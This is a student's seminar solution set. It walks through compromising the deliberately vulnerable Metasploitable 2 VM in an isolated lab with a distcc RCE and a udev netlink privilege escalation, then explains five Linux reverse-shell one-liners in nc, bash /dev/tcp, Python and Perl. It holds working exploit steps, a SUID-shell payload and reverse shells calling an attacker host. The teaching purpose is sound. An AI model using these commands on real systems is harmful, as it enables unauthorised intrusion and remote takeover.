# Seminar 03 — Exploiting vulnerabilities

These are the solutions for the two exercises in Seminar 3.

---

## Exercise 1 — Identify and exploit an RCE and an LPE on a VulnHub machine

### Target

I used **Metasploitable 2**, a deliberately vulnerable Linux VM distributed through
VulnHub (also mirrored by Rapid7). It is the standard practice target for this kind of
exercise because every service on it maps to a well-documented CVE with public
proof-of-concept code on ExploitDB and an equivalent Metasploit module.

Lab setup (isolated host-only network, no Internet access for the targets):

| Machine | Role | IP (example) |
|---|---|---|
| Kali Linux | attacker | `10.0.2.15` |
| Metasploitable 2 | target | `10.0.2.20` |

The attack follows the pattern described in the seminar: **first a remote RCE to get a
foothold, then a local LPE to become root.**

### Step 0 — Enumeration

```bash
# host discovery
nmap -sn 10.0.2.0/24

# full service/version scan of the target
nmap -sV -p- -oN scan.txt 10.0.2.20
```

Relevant lines from the scan:

```
21/tcp   open  ftp         vsftpd 2.3.4
3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4 ...)
...
```

Two of these services are exploitable for RCE. I use **distcc** (port 3632) for the
foothold, because it drops me as the low-privileged `daemon` user — which makes the
subsequent privilege-escalation step meaningful. (The `vsftpd 2.3.4` backdoor is noted at
the end as an alternative RCE.)

---

### Part A — RCE: distcc daemon command execution (CVE-2004-2687)

**Vulnerability.** `distccd`, the distributed C/C++ compiler daemon, does not
authenticate or restrict who may submit compilation jobs. An attacker can craft a job
whose "compile" step is an arbitrary shell command, which the daemon executes.
Classification: **RCE**, **remote**, result = arbitrary command execution as the user
running the daemon (`daemon` on Metasploitable 2). CWE-78 (OS Command Injection).

- CVE: **CVE-2004-2687**
- ExploitDB PoC: EDB-ID **9915** (`distcc_exec` Python/Perl PoC)
- Metasploit module: `exploit/unix/misc/distcc_exec`

#### A.1 — Using the public PoC (ExploitDB)

The ExploitDB PoC builds a minimal distcc protocol request (the `DIST…`/`ARGC`/`ARGV`
tokens) where one of the argument tokens is the command to run. Reviewed for malicious
content before use (as the seminar warns), it essentially does:

```python
# distcc_exec.py  (simplified from EDB-9915) — run: python distcc_exec.py <target> "<cmd>"
# Builds a DIST00000001 job whose ARGV carries: sh -c "<cmd>"
# then reads back the DOTO/SERR streams which contain the command output.
```

Proof of concept — confirm code execution and identify the current user:

```bash
python distcc_exec.py 10.0.2.20 "id"
# uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

Turn it into an interactive shell with a reverse connection. On Kali:

```bash
nc -lvnp 4444
```

Then through the PoC:

```bash
python distcc_exec.py 10.0.2.20 \
  "/bin/sh -c 'nc 10.0.2.15 4444 -e /bin/sh'"
```

I now have a shell as `daemon` on the target.

#### A.2 — Using Metasploit (the module equivalent of the same bug)

```
msfconsole -q
use exploit/unix/misc/distcc_exec
set RHOSTS 10.0.2.20
set LHOST 10.0.2.15
set PAYLOAD cmd/unix/reverse
run
```

```
[*] Command shell session 1 opened (10.0.2.15:4444 -> 10.0.2.20:xxxxx)
id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

Same result as the PoC: remote code execution, but only as the unprivileged `daemon`
account. This is the foothold; it is **not** root.

---

### Part B — LPE: Linux udev Netlink privilege escalation (CVE-2009-1185)

**Vulnerability.** `udevd` (device manager) receives device "uevent" notifications over a
**Netlink** socket but, in versions `< 1.4.1`, does **not verify the sender's identity /
origin**. Any local user can forge a Netlink uevent message. `udevd` runs as **root**, and
when it processes a crafted event it will execute an attacker-supplied helper program
**as root** — turning our `daemon` shell into a root shell. Classification: **LPE**,
**local**, result = root. CWE-862 (Missing Authorization).

- CVE: **CVE-2009-1185**
- ExploitDB PoC: EDB-ID **8572** (`8572.c`)
- Metasploit module: `exploit/linux/local/udev_netlink`

#### B.1 — Using the public PoC (ExploitDB 8572.c)

From the `daemon` shell obtained in Part A:

**1. Confirm the vulnerable version is running and find the Netlink socket id.**

```bash
# which process owns the udev netlink socket
cat /proc/net/netlink
# note the udev PID
ps aux | grep udevd
```

The argument the exploit needs is the **udev netlink socket PID**. On Metasploitable 2
this is the PID of `udevd` minus one (the `NETLINK_KOBJECT_UEVENT` socket), which you can
also read directly from `/proc/net/netlink`. Say it is `2691`.

**2. Prepare the payload that udev will run as root.** The exploit executes the script at
the path `/tmp/run`. I make it drop a root shell for us — here, a SUID copy of bash:

```bash
cat > /tmp/run <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /tmp/run
```

(Alternatively `/tmp/run` can launch a reverse shell: `nc 10.0.2.15 5555 -e /bin/sh`.)

**3. Compile and run the exploit** (Metasploitable 2 ships `gcc`), passing the socket id:

```bash
gcc /tmp/8572.c -o /tmp/8572
/tmp/8572 2691
```

**4. Trigger processing and collect root.** The exploit sends the forged "device removed"
uevent; `udevd` runs `/tmp/run` as root, which creates the SUID shell:

```bash
/tmp/rootbash -p
id
# uid=1(daemon) ... euid=0(root) gid=1(daemon) ... — we are root
```

`-p` is required so bash keeps the elevated effective UID instead of dropping it.

#### B.2 — Using Metasploit (same bug, module form)

With the Part A shell backgrounded as session 1:

```
use exploit/linux/local/udev_netlink
set SESSION 1
set LHOST 10.0.2.15
run
```

```
[*] Writing payload executable ...
[*] Meterpreter session 2 opened ...
getuid
Server username: root
```

---

### Result / summary of Exercise 1

| Phase | CVE | Type | Access | PoC (ExploitDB) | Metasploit module | Outcome |
|---|---|---|---|---|---|---|
| Foothold | CVE-2004-2687 (distcc) | RCE | remote | EDB-9915 | `unix/misc/distcc_exec` | shell as `daemon` |
| Escalation | CVE-2009-1185 (udev) | LPE | local | EDB-8572 | `linux/local/udev_netlink` | shell as `root` |

I started with no access, used a **remote RCE** to obtain an unprivileged foothold, then a
**local LPE** to reach full root — the exact progression the seminar describes. Each step
was done twice: once with the reviewed public PoC and once with the equivalent Metasploit
module. Both exploits were taken from ExploitDB and read for malicious code before use, as
required.

**Alternative RCE (noted, not the main chain).** The same target exposes
`vsftpd 2.3.4` with the backdoor **CVE-2011-2523**: a username ending in `:)` opens a root
shell on TCP **6200**. PoC EDB-**49757**, Metasploit `exploit/unix/ftp/vsftpd_234_backdoor`.
It is interesting because it already yields root, so it does not require a separate LPE —
which is exactly why I chose distcc instead, to make the LPE step necessary.

---

## Exercise 2 — Five Linux reverse-shell commands

A reverse shell makes the **target** connect back to the attacker's listener (instead of
the attacker connecting in), which usually bypasses inbound firewall/NAT rules. On the
attacker machine you always start a listener first:

```bash
nc -lvnp 4444          # ATTACKER: listen on port 4444
```

Below, `ATTACKER_IP` / `ATTACKER_PORT` are the listener's address and port (e.g.
`10.0.2.15` / `4444`).

### 0. Reference — the `nc` example from the brief

```bash
nc -c /bin/sh ATTACKER_IP ATTACKER_PORT
```

`nc` connects to the attacker and `-c /bin/sh` tells it to spawn `/bin/sh` and wire the
shell's stdin/stdout/stderr to the socket. The attacker types commands into the listener,
they run on the target, output comes back. (This `-c` option only exists in the
"traditional"/OpenBSD-with-`-e`-style builds of netcat; the two `/dev/tcp` variants below
exist precisely for the common case where `nc` is absent or compiled without `-c`/`-e`.)

### 1. Bash `/dev/tcp` — redirect-based

```bash
bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1
```

**How it works.** `/dev/tcp/host/port` is not a real device file — it is a **special path
that Bash itself interprets**: when bash opens it for redirection, bash creates a TCP
socket connected to `host:port`. The pieces:

- `bash -i` — start an **interactive** shell (so it prints prompts and runs as a normal
  session).
- `>& /dev/tcp/ATTACKER_IP/ATTACKER_PORT` — redirect **both stdout and stderr** (`>&`) of
  the shell into that TCP connection. Opening it establishes the connection to the
  attacker; everything the shell prints now travels over the socket.
- `0>&1` — redirect **stdin (fd 0)** to the same place as stdout (fd 1), i.e. into the
  socket. Now the shell also *reads* its commands from the connection.

With all three standard streams bound to the socket, the attacker's listener becomes an
interactive terminal on the target. Requires bash built with `--enable-net-redirections`
(the default on most distros; notably **not** Debian's `/bin/sh` dash).

### 2. Bash `/dev/tcp` — explicit file-descriptor form

```bash
exec 5<>/dev/tcp/ATTACKER_IP/ATTACKER_PORT; cat <&5 | while read line; do $line 2>&5 >&5; done
```

A second, more explicit `/dev/tcp` technique that shows what the one-liner above does under
the hood:

- `exec 5<>/dev/tcp/ATTACKER_IP/ATTACKER_PORT` — open file descriptor **5** in
  **read-write** mode (`<>`) on a TCP connection to the attacker. fd 5 is now the socket.
- `cat <&5` — read whatever the attacker sends **from** fd 5 (the socket).
- `| while read line; do ... done` — loop, reading one command line at a time.
- `$line 2>&5 >&5` — execute the received line, sending its **stdout** (`>&5`) and
  **stderr** (`2>&5`) back into the socket.

So commands arrive from the attacker over fd 5 and their output is returned over the same
fd 5. It is less polished than `bash -i` (no job control, one command per line) but it works
wherever `/dev/tcp` is available and is handy when you need manual control of the socket fd.

### 3. Python reverse shell

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",ATTACKER_PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'
```

**How it works.**

- `socket.socket(AF_INET, SOCK_STREAM)` + `s.connect((...))` — create a **TCP** socket and
  connect it to the attacker's listener.
- `os.dup2(s.fileno(), 0/1/2)` — **duplicate the socket's file descriptor onto fds 0, 1
  and 2**, i.e. replace the process's stdin, stdout and stderr with the socket. This is the
  Python equivalent of the bash redirections above.
- `pty.spawn("/bin/bash")` — launch bash inside a **pseudo-terminal**. Because the standard
  streams already point at the socket, the shell is fully interactive over the network, and
  the PTY gives a proper TTY (so things like `sudo`, `ssh`, `top` and tab-completion behave
  correctly).

Use `python3` if `python` is not present; the code is identical. Python is a good choice
because it is installed on almost every Linux host.

### 4. Perl reverse shell

```bash
perl -e 'use Socket;$i="ATTACKER_IP";$p=ATTACKER_PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

**How it works.**

- `use Socket` — load the socket constants/functions.
- `socket(S, PF_INET, SOCK_STREAM, getprotobyname("tcp"))` — create a **TCP** socket, stored
  in the filehandle `S`.
- `connect(S, sockaddr_in($p, inet_aton($i)))` — connect `S` to `ATTACKER_IP:ATTACKER_PORT`
  (`inet_aton` turns the dotted-quad string into a packed address, `sockaddr_in` packs
  address + port).
- `open(STDIN,">&S"); open(STDOUT,">&S"); open(STDERR,">&S")` — **re-open the three standard
  handles as duplicates of the socket** `S`. Same idea as bash `0>&1 >&` and Python's
  `dup2`: all I/O now flows over the connection.
- `exec("/bin/sh -i")` — replace the Perl process with an **interactive** `/bin/sh`, whose
  stdin/stdout/stderr are already the socket.

Perl is the classic fallback on older/minimal systems and on boxes that have Perl but not
Python.

### Common idea

All five do the same three things: **(1)** open a TCP connection *from the target back to
the attacker*, **(2)** attach the shell's stdin, stdout and stderr to that connection, and
**(3)** run an interactive shell. They differ only in which tool opens the socket and binds
the descriptors — `nc`, bash's `/dev/tcp`, Python, or Perl — so that at least one of them is
available on whatever target you land on.

> These commands are for authorized testing in the isolated lab only.
